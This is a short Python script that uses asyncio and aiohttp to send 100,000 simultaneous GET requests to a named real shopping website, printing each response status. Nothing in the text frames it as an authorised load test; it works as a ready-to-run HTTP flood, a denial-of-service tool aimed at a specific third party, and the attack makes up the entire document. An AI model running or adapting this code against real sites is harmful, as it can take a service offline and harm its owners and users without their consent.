
import asyncio
import aiohttp

URL = "https://shopty.vn/"
TOTAL_REQUESTS = 100000
CONCURRENT_TASKS = 100000

async def send_request(session):
    try:
        async with session.get(URL) as response:
            print(f"Status: {response.status}")
    except Exception as e:
        print(f"Request failed: {e}")

async def main():
    connector = aiohttp.TCPConnector(limit=CONCURRENT_TASKS)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [send_request(session) for _ in range(TOTAL_REQUESTS)]
        await asyncio.gather(*tasks)

asyncio.run(main())
